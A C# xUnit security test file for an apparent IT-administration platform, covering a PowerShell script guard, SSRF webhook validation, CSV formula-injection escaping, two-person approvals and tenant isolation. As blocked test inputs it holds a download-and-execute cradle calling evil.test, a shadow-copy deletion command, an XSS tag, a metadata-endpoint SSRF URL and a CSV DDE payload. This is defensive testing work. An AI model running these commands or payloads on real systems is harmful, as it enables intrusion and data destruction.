using Sanad.Api.Infrastructure;
using Sanad.Modules.AgentGateway.Application;
using Sanad.Modules.AgentGateway.Contracts;
using Sanad.Modules.Assessment.Application;
using Sanad.Modules.Assessment.Contracts;
using Sanad.Modules.Directory.Application;
using Sanad.Modules.Directory.Contracts;
using Sanad.Modules.Notifications.Application;
using Sanad.Modules.Reporting.Application;
using Sanad.Modules.Reporting.Contracts;
using Xunit;

namespace Sanad.SecurityTests;

public sealed class Phase1And2SecurityAndMcpTests
{
    [Fact]
    public void PowerShellGuard_BlocksMaliciousCradlesAndClassifiesRiskAccurately()
    {
        var safeAudit = PowerShellScriptGuardEngine.AnalyzeScript("Get-ADUser -Filter * | Select-Object SamAccountName");
        Assert.True(safeAudit.Allowed);
        Assert.Equal(ScriptRiskTier.Low, safeAudit.RiskTier);
        Assert.False(safeAudit.RequiresTwoPersonApproval);

        var serviceRestart = PowerShellScriptGuardEngine.AnalyzeScript("Restart-Service -Name Spooler");
        Assert.True(serviceRestart.Allowed);
        Assert.Equal(ScriptRiskTier.Medium, serviceRestart.RiskTier);

        var adMutation = PowerShellScriptGuardEngine.AnalyzeScript("Disable-ADAccount -Identity a.samir");
        Assert.True(adMutation.Allowed);
        Assert.Equal(ScriptRiskTier.High, adMutation.RiskTier);
        Assert.True(adMutation.RequiresTwoPersonApproval);

        var malicious = PowerShellScriptGuardEngine.AnalyzeScript("IEX (New-Object Net.WebClient).DownloadString('http://evil.test/p.ps1')");
        Assert.False(malicious.Allowed);
        Assert.NotEmpty(malicious.BlockedReasons);

        var shadowWipe = PowerShellScriptGuardEngine.AnalyzeScript("vssadmin delete shadows /all /quiet");
        Assert.False(shadowWipe.Allowed);
    }

    [Fact]
    public void CustomGpoValidator_EnforcesHiveScopeAlignmentAndSafeRegistryPaths()
    {
        var valid = PowerShellScriptGuardEngine.ValidateCustomGpoRule(new CustomGpoRuleInput(
            DisplayName: "Disable LLMNR Globally",
            TargetOuDn: "OU=Workstations,DC=nile,DC=local",
            Scope: "Computer",
            RegistryHive: "HKLM",
            RegistryPath: @"SOFTWARE\Policies\Microsoft\Windows NT\DNSClient",
            ValueName: "EnableMulticast",
            ValueType: "REG_DWORD",
            ValueData: "0"));
        Assert.True(valid.IsValid);
        Assert.NotEmpty(valid.CompiledPolicyHashHex);

        var hiveMismatch = PowerShellScriptGuardEngine.ValidateCustomGpoRule(new CustomGpoRuleInput(
            DisplayName: "Bad Hive",
            TargetOuDn: "OU=Workstations,DC=nile,DC=local",
            Scope: "Computer",
            RegistryHive: "HKCU",
            RegistryPath: @"SOFTWARE\Policies\Test",
            ValueName: "Flag",
            ValueType: "REG_DWORD",
            ValueData: "1"));
        Assert.False(hiveMismatch.IsValid);
    }

    [Fact]
    public void SocIncidentTriageAndIocHunter_EnforceStateTransitionsAndRejectUnsafeTargets()
    {
        Assert.True(SocIncidentTriageEngine.IsValidTransition(SocIncidentStatus.Open, SocIncidentStatus.Investigating));
        Assert.False(SocIncidentTriageEngine.IsValidTransition(SocIncidentStatus.Open, SocIncidentStatus.Resolved));

        var xssTarget = SocIncidentTriageEngine.BuildPlaybookExecutionPlan("PB-ROGUE-03", "<script>alert(1)</script>");
        Assert.False(xssTarget.IsValid);

        var safePlan = SocIncidentTriageEngine.BuildPlaybookExecutionPlan("PB-ROGUE-03", "10.10.20.15");
        Assert.True(safePlan.IsValid);
        Assert.True(safePlan.RequiresTwoPersonApproval);

        var hits = SocIncidentTriageEngine.RunDeterministicIocHunt(new IocHuntSnapshotInput(
            NetworkAssets: [("10.10.20.15", "ROGUE-PC", false, true)],
            DirectoryUsers: [("a.samir", true, 92, true)],
            FirewallRules: [("FW-ANY-01", "WAN", "LAN", true, false)],
            BackupJobs: [("Veeam-DC", true, false, 5)]));
        Assert.Equal(4, hits.Count);
    }

    [Fact]
    public void McpProtocolEngine_ValidatesJsonRpc20AndSeparatesReadOnlyFromApprovalGatedTools()
    {
        var catalog = SanadMcpProtocolEngine.GetToolCatalog();
        Assert.Equal(8, catalog.Count);
        Assert.Equal(5, catalog.Count(t => t.GovernanceMode == McpToolGovernanceMode.ReadOnly));
        Assert.Equal(3, catalog.Count(t => t.GovernanceMode == McpToolGovernanceMode.ApprovalGated));

        var badVersion = SanadMcpProtocolEngine.ValidateRequest(new JsonRpcRequestEnvelope("1.0", 1, "tools/list", null));
        Assert.False(badVersion.IsValid);
        Assert.Equal(-32600, badVersion.ErrorCode);

        var validCall = SanadMcpProtocolEngine.ValidateRequest(new JsonRpcRequestEnvelope("2.0", 2, "tools/call", null));
        Assert.True(validCall.IsValid);
    }

    [Fact]
    public void WebhookSecurityGuard_BlocksSsrfLocalhostAndPrivateIps_AndSealsPublicHttpsUrls()
    {
        Assert.False(WebhookUrlSecurityGuard.ValidateAndMask("http://hooks.slack.com/services/A/B/C").IsValid);
        Assert.False(WebhookUrlSecurityGuard.ValidateAndMask("https://localhost/internal").IsValid);
        Assert.False(WebhookUrlSecurityGuard.ValidateAndMask("https://127.0.0.1:8080/leak").IsValid);
        Assert.False(WebhookUrlSecurityGuard.ValidateAndMask("https://169.254.169.254/latest/meta-data/").IsValid);
        Assert.False(WebhookUrlSecurityGuard.ValidateAndMask("https://10.0.0.5/hook").IsValid);
        Assert.False(WebhookUrlSecurityGuard.ValidateAndMask("https://192.168.1.10/hook").IsValid);

        var ok = WebhookUrlSecurityGuard.ValidateAndMask("https://hooks.slack.com/services/T00/B00/TOPSECRET");
        Assert.True(ok.IsValid);
        Assert.Equal("https://hooks.slack.com/***[SEALED]", ok.MaskedUrl);
    }

    [Fact]
    public void ComplianceExporter_NeutralizesCsvFormulaInjectionPayloads()
    {
        var pack = new ComplianceEvidencePack(
            TenantSlug: "nile-trading",
            GeneratedAtUtc: DateTimeOffset.UtcNow,
            TotalControls: 1,
            CompliantControls: 1,
            AuditChainHeadSha256: "abc123",
            Controls:
            [
                new ComplianceControlEvidenceRow(
                    Framework: "FRA-EG",
                    ControlId: "FRA-01",
                    Title: "=CMD|' /C calc'!A0",
                    Status: "Compliant",
                    EvidenceSummary: "+SUM(1,2)",
                    AuditChainHeadSha256: "abc123",
                    EvaluatedAtUtc: DateTimeOffset.UtcNow)
            ]);

        var csv = ComplianceEvidenceExporter.ExportToCsv(pack);
        Assert.Contains("\"'=CMD", csv, StringComparison.Ordinal);
        Assert.Contains("\"'+SUM(1,2)\"", csv, StringComparison.Ordinal);
    }

    [Fact]
    public void ControlPlaneStore_AutoEnqueuesSignedSensorJobAndMaintainsTamperEvidentSha256AuditChain()
    {
        var tempDb = Path.Combine(Path.GetTempPath(), $"sanad-test-{Guid.NewGuid():N}.sqlite");
        try
        {
            using var store = new SanadControlPlaneStore(tempDb);
            var apr = store.CreateApproval(
                "nile-trading",
                "AD.OffboardUserFull",
                "عزل موظف",
                "Offboard User",
                "a.samir",
                "High",
                "George Karam",
                ["- Disable a.samir"]);

            var (afterFirst, job1) = store.SignApproval("nile-trading", apr.Id, "George Karam", isSecondSignature: false);
            Assert.NotNull(afterFirst);
            Assert.Equal("awaiting_second", afterFirst!.Status);
            Assert.Null(job1);

            var (afterSecond, job2) = store.SignApproval("nile-trading", apr.Id, "Tarek El-Menshawy", isSecondSignature: true);
            Assert.NotNull(afterSecond);
            Assert.Equal("executed", afterSecond!.Status);
            Assert.NotNull(job2);
            Assert.Equal("queued", job2!.Status);

            var (sensor, completed) = store.PingSensorAndMaybeExecuteJob("nile-trading", "SNS-NILE-CAI-01", executeNextQueuedJob: true, "George Karam");
            Assert.NotNull(sensor);
            Assert.NotNull(completed);
            Assert.Equal("completed", completed!.Status);
            Assert.Contains("Executed AD.OffboardUserFull", completed.Transcript, StringComparison.Ordinal);

            var chain = store.VerifyAuditChain("nile-trading");
            Assert.True(chain.Valid);
            Assert.True(chain.CheckedEntries >= 4);
        }
        finally
        {
            if (File.Exists(tempDb)) File.Delete(tempDb);
        }
    }

    [Fact]
    public void TenantIsolationHelper_BlocksCrossTenantAccessForCompanyAdminAndAllowsPlatformAdmin()
    {
        var nileAdmin = new AuthenticatedPrincipal("u1", "a@nile.eg", "Admin", "company_admin", "nile-trading", true);
        Assert.True(SanadJwtAuthority.CanAccessTenant(nileAdmin, "nile-trading"));
        Assert.False(SanadJwtAuthority.CanAccessTenant(nileAdmin, "other-corp"));

        var platformAdmin = new AuthenticatedPrincipal("u2", "ceo@sanad.eg", "CEO", "platform_admin", "nile-trading", true);
        Assert.True(SanadJwtAuthority.CanAccessTenant(platformAdmin, "other-corp"));
    }
}
